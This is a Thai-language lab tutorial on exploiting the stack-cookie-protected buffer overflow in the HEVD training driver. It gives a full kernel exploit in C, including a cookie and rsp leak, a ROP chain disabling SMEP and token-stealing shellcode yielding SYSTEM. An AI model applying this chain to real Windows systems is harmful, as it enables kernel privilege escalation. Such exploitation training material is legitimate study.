---
title: "HEVD: Stack Buffer Overflow (GS)"
order: 20
draft: true
description: Stack Buffer Overflow ตัวเดิม แต่รอบนี้มี Stack Cookie มาขวาง แล้วเราจะรู้ค่า Cookie ของ Kernel ได้ยังไง ?
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/hevd-stack-buffer-overflow-gs/cover.png
downloads:
  - name: win-hevd-stack-overflow-gs.zip
    url: /downloads/pwnbook/windows/win-hevd-stack-overflow-gs.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ในบท [Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) function ที่มีช่องโหว่มันไม่มี `Stack Cookie` เลย เรา overflow ไปทับ `Return Address` ได้ตรง ๆ

แต่ `Driver` ของจริงแทบทุกตัว compile ด้วย `/GS` ครับ เพราะฉะนั้นแล้วบทนี้เราจะมาเจอกับ function เดิม version ที่มี `Stack Cookie` กัน

ฝั่ง User เราเคยผ่านมันมาแล้วในบท [/GS Bypass](/pwnbook/windows/stack-based/gs-bypass/) ด้วยการ **leak ค่า cookie ออกมาก่อน แล้วเขียนกลับไปให้เหมือนเดิม** ฝั่ง `Kernel` ก็ใช้แนวคิดเดียวกันเป๊ะครับ ต่างกันแค่ว่าเราจะ leak มันออกมายังไง

> [!IMPORTANT]
> บทนี้ใช้ `read64()` จากบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) เป็นตัว leak และ ใช้ `ROP` chain กับ shellcode จากบท [Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) ทั้งชุด ถ้ายังไม่ได้อ่าน 2 บทนั้นแนะนำให้กลับไปอ่านก่อนนะครับ

----
# ช่องโหว่

source อยู่ในไฟล์ [BufferOverflowStackGS.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/BufferOverflowStackGS.c)

```c title="BufferOverflowStackGS.c (ตัดมาบางส่วน)" {4,10}
NTSTATUS TriggerBufferOverflowStackGS(_In_ PVOID UserBuffer, _In_ SIZE_T Size)
{
    NTSTATUS Status = STATUS_SUCCESS;
    UCHAR KernelBuffer[BUFFER_SIZE] = { 0 };            // [1] 512 bytes

    __try
    {
        ProbeForRead(UserBuffer, sizeof(KernelBuffer), (ULONG)__alignof(UCHAR));
        ...
        RtlCopyMemory((PVOID)KernelBuffer, UserBuffer, Size);   // [2] Size มาจากเรา
    }
    ...
}
```

บัคเดิมเลยครับ `KernelBuffer` มีที่ 512 bytes (`0x200`) แต่ `RtlCopyMemory` ใช้ `Size` ที่เราส่งมา

| | ค่า |
|:---|:---|
| `IOCTL` code | `0x222007` |
| ขนาด buffer | `0x200` bytes |

สิ่งที่ต่างคือสิ่งที่ compiler ใส่เพิ่มมาให้ครับ

```asm title="WinDbg : uf HEVD!TriggerBufferOverflowStackGS (ตัดมาบางส่วน)" {8-10,14-16}
HEVD!TriggerBufferOverflowStackGS:
    mov     qword ptr [rsp+18h],rbx
    push    rsi
    push    rdi
    push    r12
    push    r14
    push    r15
    sub     rsp,230h
    mov     rax,qword ptr [HEVD!__security_cookie]      ; [1]
    xor     rax,rsp                                     ; [2]
    mov     qword ptr [rsp+220h],rax                    ; [3]
    ...
    lea     rcx,[rsp+20h]                               ; KernelBuffer
    call    HEVD!memcpy
    ...
    mov     rcx,qword ptr [rsp+220h]                    ; [4]
    xor     rcx,rsp
    call    HEVD!__security_check_cookie
    mov     rbx,qword ptr [rsp+270h]
    add     rsp,230h
    pop     r15
    pop     r14
    pop     r12
    pop     rdi
    pop     rsi
    ret
```

- `[1]` หยิบค่า `__security_cookie` ซึ่งเป็นตัวแปร global ของ `HEVD.sys` (`Driver` แต่ละตัวมี cookie เป็นของตัวเอง)
- `[2]` เอาไป `xor` กับ `rsp`
- `[3]` แล้ววางไว้ที่ `rsp+0x220` ซึ่งอยู่ต่อจาก `KernelBuffer` พอดี
- `[4]` ก่อน `ret` ก็หยิบกลับมา `xor` กับ `rsp` อีกรอบ แล้วเช็คว่ายังตรงกับ `__security_cookie` อยู่ไหม

เหมือนฝั่ง User ทุกอย่างเลยครับ

```stack title="Stack ของ TriggerBufferOverflowStackGS"
rsp+0x020 | KernelBuffer[0x200] | `memcpy` เขียนจากตรงนี้ #gold
* rsp+0x220 | Stack Cookie | `__security_cookie ^ rsp`
rsp+0x228 | (padding)
rsp+0x230 | saved r15
rsp+0x238 | saved r14
rsp+0x240 | saved r12
rsp+0x248 | saved rdi
rsp+0x250 | saved rsi
! rsp+0x258 | Return Address | กลับไปที่ `BufferOverflowStackGSIoctlHandler`
```

เพราะฉะนั้นแล้วนับจากต้น buffer cookie อยู่ที่ offset `0x200` และ `Return Address` อยู่ที่ offset `0x238` ครับ

## ลองทับ cookie ดู

แค่ทฤษฎีเฉย ๆ อาจจะไม่เห็นภาพ เรามาดูของจริงกันดีกว่าครับ ผมส่ง `"A"` ไป `0x208` bytes คือเต็ม buffer แล้วเลยไปทับ cookie พอดี ยังไม่ถึง `Return Address` ด้วยซ้ำ

```c title="crash.c"
// crash.c : เขียนทับ Stack Cookie ของ TriggerBufferOverflowStackGS
#include <stdio.h>
#include <string.h>
#include <windows.h>

#define IOCTL_STACK_OVERFLOW_GS 0x222007

int main(void) {
    char  buf[0x208];                                       // buffer 0x200 + cookie 8 bytes
    DWORD ret;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    memset(buf, 'A', sizeof(buf));
    puts("[+] sending 0x208 bytes");
    DeviceIoControl(h, IOCTL_STACK_OVERFLOW_GS, buf, sizeof(buf), NULL, 0, &ret, NULL);
    puts("[?] still alive");
    return 0;
}
```

![bsod](/images/pwnbook/windows/kernel-data-only/hevd-stack-buffer-overflow-gs/bsod.jpg "ทับ cookie ผิดค่า = จอฟ้า")

```text title="WinDbg (เปิด minidump หลังเครื่อง reboot)"
Bugcheck code 000000F7
HEVD!__report_gsfailure
HEVD!TriggerBufferOverflowStackGS
HEVD!BufferOverflowStackGSIoctlHandler
HEVD!IrpDeviceIoCtlHandler
```

จอฟ้าทันทีครับ 555 และ `Stop code` รอบนี้คือ **`DRIVER_OVERRAN_STACK_BUFFER`** (Bug Check `0xF7`) Windows บอกเราตรง ๆ เลยว่า "มี `Driver` เขียนเกิน buffer บน stack นะ"

ฝั่ง User ถ้า cookie ผิด โปรแกรมก็แค่ปิดตัวเอง แต่ใน `Kernel` ไม่มีใครให้ปิดแล้วครับ ทั้งเครื่องเลยต้องหยุด เพราะฉะนั้นแล้วเรา **เดา cookie ไม่ได้เลยแม้แต่ครั้งเดียว**

# หาค่า Cookie

ค่าที่อยู่บน stack คือ `__security_cookie ^ rsp` เราเลยต้องรู้ 2 อย่างครับ

| สิ่งที่ต้องรู้ | อยู่ที่ไหน |
|:---|:---|
| `__security_cookie` | ตัวแปร global ใน `.data` ของ `HEVD.sys` (`HEVD + 0x3000`) |
| `rsp` ตอนอยู่ใน `TriggerBufferOverflowStackGS` | address บน stack ของ thread เรา |

ทั้ง 2 อย่างอยู่ใน memory ของ `Kernel` และ เรามี `read64()` จากบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) อยู่แล้ว 😏

> 🤔 "มีทั้ง Arbitrary Read ทั้ง Arbitrary Write แล้ว จะมา overflow ทำไมอีก ?"

ถูกครับ 555 ถ้าเป็นของจริงเราจบที่ data-only ไปแล้ว แต่ประเด็นของบทนี้คือ **`Stack Cookie` ไม่ได้กัน overflow ถ้าเรามี leak** และ leak ในโลกจริงก็ไม่จำเป็นต้องเป็น Arbitrary Read เต็มรูปแบบ แค่ `Driver` ส่งข้อมูลบน stack ที่ยังไม่ได้ล้างกลับมาให้เรา ก็อาจมี cookie ติดมาด้วยแล้ว

## __security_cookie

ตัวแรกง่ายมากครับ อ่านตรง ๆ ได้เลย

```c
u64 cookie = read64(hevd_base + 0x3000);                // HEVD!__security_cookie
```

```text title="WinDbg"
lkd> dq HEVD!__security_cookie L1
fffff802`5d143000  0000495b`3fc634d5
```

## rsp

ตัวนี้ยากกว่าครับ เพราะ stack ของ `Kernel` เป็นของใครของมัน แต่ละ thread มี stack ของตัวเอง เราต้องหา stack ของ **thread เรา** ให้เจอก่อน

จากบท [Type Confusion](/pwnbook/windows/kernel-stack-based/hevd-type-confusion/) เรารู้แล้วว่า `_KTHREAD` มี field `InitialStack` (`+0x28`) ที่บอกว่า stack ของ thread เริ่มที่ไหน ตอนนั้น shellcode อ่านจาก `gs:[0x188]` ได้เลย แต่ตอนนี้เรายังไม่ได้รันโค้ดใน `Kernel` เราต้องไล่หา `_KTHREAD` ของตัวเองด้วย `read64()`

```flow title="จาก Process ไปถึง Stack"
_EPROCESS ของเรา | ไล่ `ActiveProcessLinks` จนเจอ PID ของเรา | เหมือนบท Arbitrary Write
_EPROCESS + 0x5e0 | `ThreadListHead` | list ของ thread ทั้งหมดใน Process
_ETHREAD | ไล่จนเจอ `Cid.UniqueThread` (`+0x4d0`) ตรงกับ `GetCurrentThreadId()` | list ต่อกันด้วย `ThreadListEntry` (`+0x538`)
+ _ETHREAD + 0x28 | `InitialStack` | `_KTHREAD` อยู่ต้น `_ETHREAD` พอดี
```

ได้ `InitialStack` มาแล้ว แต่ `rsp` ตอนอยู่ใน function ของ `HEVD` มันอยู่ลึกลงมาจากตรงนั้นอีก (ผ่าน `nt!NtDeviceIoControlFile`, `nt!IofCallDriver` ... มาหลายชั้น)

> 🤔 "แล้วจะรู้ได้ยังไงว่าลึกเท่าไหร่ ?"

ใช้ท่าเดิมจากบท `Type Confusion` ครับ **ไล่หา `Return Address` ที่เรารู้ค่า** ตอนที่ `read64()` ของเรากำลังทำงานอยู่ใน `Kernel` บน stack ของ thread เราก็ต้องมี `Return Address` ที่จะกลับเข้า `IrpDeviceIoCtlHandler` อยู่แน่ ๆ

```asm title="WinDbg : HEVD!IrpDeviceIoCtlHandler (ตัดมาบางส่วน)" {2,5}
    call    HEVD!ArbitraryWriteIoctlHandler
    lea     r8,[HEVD! ?? ::NNGAKEGL::`string']          ; HEVD + 0x851f3
    ...
    call    HEVD!BufferOverflowStackGSIoctlHandler
    lea     r8,[HEVD! ?? ::NNGAKEGL::`string']          ; HEVD + 0x85223
```

`IrpDeviceIoCtlHandler` เรียก handler ทุกตัวจาก frame เดียวกัน เพราะฉะนั้นแล้ว **ช่องที่เก็บ `Return Address` ของ handler จะเป็นช่องเดียวกันเสมอ** ไม่ว่าจะเรียก `IOCTL` ตัวไหน (ถ้ามาจาก thread เดิม) เราเลยใช้ `read64()` ไล่หาช่องที่มีค่า `HEVD + 0x851f3` แล้วนับต่อจากช่องนั้นลงไปได้เลย

```memory
id: gs-rsp
title: จากช่อง Return Address ของ handler ไปถึง rsp
caption: `IrpDeviceIoCtlHandler` สั่ง `call` handler ช่องนี้คือช่องที่เราไล่หาเจอด้วย `read64()` ขอเรียกว่า `X`
[Stack]
X       | กลับไป IrpDeviceIoCtlHandler | Return Address ของ handler <- rsp
X-0x28  | frame ของ IoctlHandler       | sub rsp, 0x28 #hidden
X-0x30  | กลับไป IoctlHandler          | Return Address ของ Trigger #hidden
X-0x58  | saved rsi, rdi, r12, r14, r15 | push 5 ตัว #hidden
X-0x68  | Stack Cookie                 | rsp+0x220 #hidden
X-0x268 | KernelBuffer[0x200]          | rsp+0x20 #hidden
X-0x288 | (shadow space)               | rsp #hidden
--- `BufferOverflowStackGSIoctlHandler` เริ่มด้วย `sub rsp, 0x28`
X-0x28 #gold
rsp -> X-0x28
--- แล้ว `call TriggerBufferOverflowStackGS` ซึ่ง `push` `Return Address` ลงไปอีก 8 bytes
X-0x28 #none
X-0x30 #gold
rsp -> X-0x30
--- `Trigger` `push` register 5 ตัว (`0x28` bytes)
X-0x30 #none
X-0x58 #gold
rsp -> X-0x58
--- แล้ว `sub rsp, 0x230` เพราะฉะนั้นแล้ว `rsp` = `X - 0x288`
X-0x58 #none
X-0x288 #gold
X-0x268 #dim
rsp -> X-0x288
--- cookie ที่ถูกต้องคือ `__security_cookie ^ (X - 0x288)` และ มันอยู่ที่ `rsp+0x220`
X-0x68 #green
```

```c
u64 slot = stack - 8;
while (read64(slot) != hevd_base + 0x851f3) slot -= 8;  // X
u64 rsp = slot - 0x288;
```

# Payload

ที่เหลือคือของเดิมจากบท Stack Buffer Overflow ทั้งหมดครับ แค่ต้องวาง cookie กลับไปให้ถูกที่

```payload title="buffer ที่ส่งให้ DeviceIoControl"
mark: 0x200 = Stack Cookie
mark: 0x238 = return address
"A" * 0x200 | `KernelBuffer` #dim
cookie[8] | `__security_cookie ^ rsp` ค่าเดิมเป๊ะ #green
"A" * 0x30 | padding + `r15`, `r14`, `r12`, `rdi`, `rsi` #dim
p64(nt + 0x21e64d) | `pop rcx ; ret` ทับ Return Address #red
p64(0x2506f8) | `CR4` ที่ปิด `SMEP` #gold
p64(nt + 0x3b0c37) | `mov cr4, rcx ; ret` #red
p64(shellcode) | address ใน User space #green
```

> 🤔 "shellcode ตอนเก็บกวาดต้องแก้อะไรไหม ?"

ไม่ต้องเลยครับ handler ของ `IOCTL` นี้หน้าตาเหมือนตัวเดิมทุกอย่าง (`sub rsp, 28h` → `call` → `add rsp, 28h` → `ret`) หลัง `ROP` chain 4 ช่องของเรา `rsp` เลยห่างจาก `Return Address` ของ handler อยู่ `0x10` เท่าเดิม และ register ที่โดนทับก็ชุดเดิม (`rbx`, `rsi`, `rdi`, `r12`, `r14`, `r15`) shellcode ตัวเก่าใช้ได้ทั้งดุ้น

# Exploit

```c title="exploit.c" collapse={39-59} {84,88-96,100-102,115}
// exploit.c : HEVD Stack Buffer Overflow GS (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_STACK_OVERFLOW_GS 0x222007
#define IOCTL_ARBITRARY_WRITE   0x22200B

#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8

#define OFF_PID       0x440             // _EPROCESS.UniqueProcessId
#define OFF_LINKS     0x448             // _EPROCESS.ActiveProcessLinks
#define OFF_THREADS   0x5e0             // _EPROCESS.ThreadListHead
#define OFF_TLIST     0x538             // _ETHREAD.ThreadListEntry
#define OFF_TID       0x4d0             // _ETHREAD.Cid.UniqueThread
#define OFF_INITSTACK 0x28              // _KTHREAD.InitialStack

#define HEVD_COOKIE   0x3000            // HEVD!__security_cookie
#define HEVD_AW_RET   0x851f3           // Return Address หลัง call ArbitraryWriteIoctlHandler

typedef unsigned long long u64;
typedef struct { u64 *What; u64 *Where; } WRITE_WHAT_WHERE;

HANDLE hevd;

u64 read64(u64 addr) {
    u64 value = 0;
    WRITE_WHAT_WHERE req = { (u64 *)addr, &value };
    DWORD ret;
    DeviceIoControl(hevd, IOCTL_ARBITRARY_WRITE, &req, sizeof(req), NULL, 0, &ret, NULL);
    return value;
}

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x4d, 0x31, 0xe4,                                       // xor r12, r12             ; --- เก็บกวาด ---
    0x4d, 0x31, 0xff,                                       // xor r15, r15
    0xbb, 0x03, 0x00, 0x00, 0x00,                           // mov ebx, 3
    0xbf, 0x4d, 0x00, 0x00, 0x00,                           // mov edi, 0x4d
    0x31, 0xc0,                                             // xor eax, eax             ; STATUS_SUCCESS
    0x48, 0x83, 0xc4, 0x10,                                 // add rsp, 0x10
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed, ret;
    char   name[64];
    char   buf[0x238 + 0x20];
    u64    nt, hevd_base = 0;

    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                       GENERIC_READ | GENERIC_WRITE, 0, NULL,
                       OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [1] base ของ Kernel และ ของ HEVD
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    nt = (u64)drivers[0];
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        GetDeviceDriverBaseNameA(drivers[i], name, sizeof(name));
        if (!_stricmp(name, "HEVD.sys")) hevd_base = (u64)drivers[i];
    }
    printf("[+] nt base           = %llx\n", nt);
    printf("[+] HEVD base         = %llx\n", hevd_base);

    // [2] __security_cookie อยู่ใน .data ของ HEVD
    u64 cookie = read64(hevd_base + HEVD_COOKIE);
    printf("[+] __security_cookie = %llx\n", cookie);

    // [3] หา _ETHREAD ของเรา แล้วอ่าน InitialStack
    HMODULE user_nt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    u64 proc = read64(nt + ((u64)GetProcAddress(user_nt, "PsInitialSystemProcess") - (u64)user_nt));
    while (read64(proc + OFF_PID) != GetCurrentProcessId())
        proc = read64(proc + OFF_LINKS) - OFF_LINKS;
    u64 thread = read64(proc + OFF_THREADS) - OFF_TLIST;
    while (read64(thread + OFF_TID) != GetCurrentThreadId())
        thread = read64(thread + OFF_TLIST) - OFF_TLIST;
    u64 stack = read64(thread + OFF_INITSTACK);
    printf("[+] our _ETHREAD      = %llx\n", thread);
    printf("[+] InitialStack      = %llx\n", stack);

    // [4] ไล่ stack ลงมาหา Return Address ของ IoctlHandler
    u64 slot = stack - 8;
    while (read64(slot) != hevd_base + HEVD_AW_RET) slot -= 8;
    u64 rsp = slot - 0x288;
    printf("[+] handler ret slot  = %llx\n", slot);
    printf("[+] rsp in Trigger    = %llx\n", rsp);
    printf("[+] cookie on stack   = %llx\n", cookie ^ rsp);

    // [5] shellcode ชุดเดิม
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(u64 *)(shellcode + 0x53) = CR4_ORIGINAL;
    *(u64 *)(shellcode + 0x5d) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    // [6] payload : cookie ต้องถูกต้อง
    memset(buf, 'A', sizeof(buf));
    *(u64 *)(buf + 0x200) = cookie ^ rsp;
    u64 *rop = (u64 *)(buf + 0x238);
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (u64)sc;

    puts("[+] sending payload");
    DeviceIoControl(hevd, IOCTL_STACK_OVERFLOW_GS, buf, sizeof(buf), NULL, 0, &ret, NULL);

    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

- `[2]` อ่าน `__security_cookie` ตรง ๆ
- `[3]` ไล่หา `_ETHREAD` ของ thread เรา แล้วอ่าน `InitialStack`
- `[4]` ไล่ stack ลงมาจนเจอ `Return Address` ของ handler แล้วลบ `0x288` ก็ได้ `rsp`
- `[6]` วาง `cookie ^ rsp` กลับไปที่ offset `0x200`

![system](/images/pwnbook/windows/kernel-data-only/hevd-stack-buffer-overflow-gs/gs-system.png "cookie ถูก = ผ่านฉลุย")

`nt authority\system` ครับ ^^ ผมรันไป 5 รอบ ไม่จอฟ้าเลยสักรอบ และ ทุกรอบช่อง `X` อยู่ห่างจาก `InitialStack` เท่ากันเป๊ะ (`0x4c8`) เพราะทางเดินจาก `syscall` มาถึง `HEVD` มันเหมือนเดิมทุกครั้ง

> [!NOTE]
> `rsp` ต้องเป็นของ **thread เดียวกัน** กับที่ส่ง payload นะครับ ถ้า leak จาก thread หนึ่งแล้วไป overflow จากอีก thread ค่า `rsp` จะไม่ตรง แล้วก็จอฟ้า `0xF7`

# สรุป

| | Stack Buffer Overflow | Stack Buffer Overflow (GS) |
|:---|:---|:---|
| ขนาด buffer | `0x800` | `0x200` |
| `Stack Cookie` | ไม่มี | `__security_cookie ^ rsp` |
| ถ้าทับ cookie ผิด | - | จอฟ้า `DRIVER_OVERRAN_STACK_BUFFER` (`0xF7`) |
| สิ่งที่ต้อง leak | base ของ `nt` | base ของ `nt`, `__security_cookie`, `rsp` |
| `ROP` chain และ shellcode | ชุดเดิม | ชุดเดิม |

- `/GS` ใน `Kernel` ทำงานเหมือนฝั่ง User ทุกอย่าง ต่างกันที่ถ้าเช็คไม่ผ่าน **ทั้งเครื่องดับ** เราเลยลองผิดไม่ได้
- cookie เป็นของ `Driver` แต่ละตัว และ ถูก `xor` กับ `rsp` เพราะฉะนั้นแล้วต้อง leak ทั้ง 2 ค่า
- ถ้ามี leak ที่อ่าน memory ของ `Kernel` ได้ `Stack Cookie` ก็ไม่ได้ช่วยอะไรแล้วครับ

ไฟล์ทั้งหมดอยู่ใน `win-hevd-stack-overflow-gs.zip` ด้านบนนะครับ
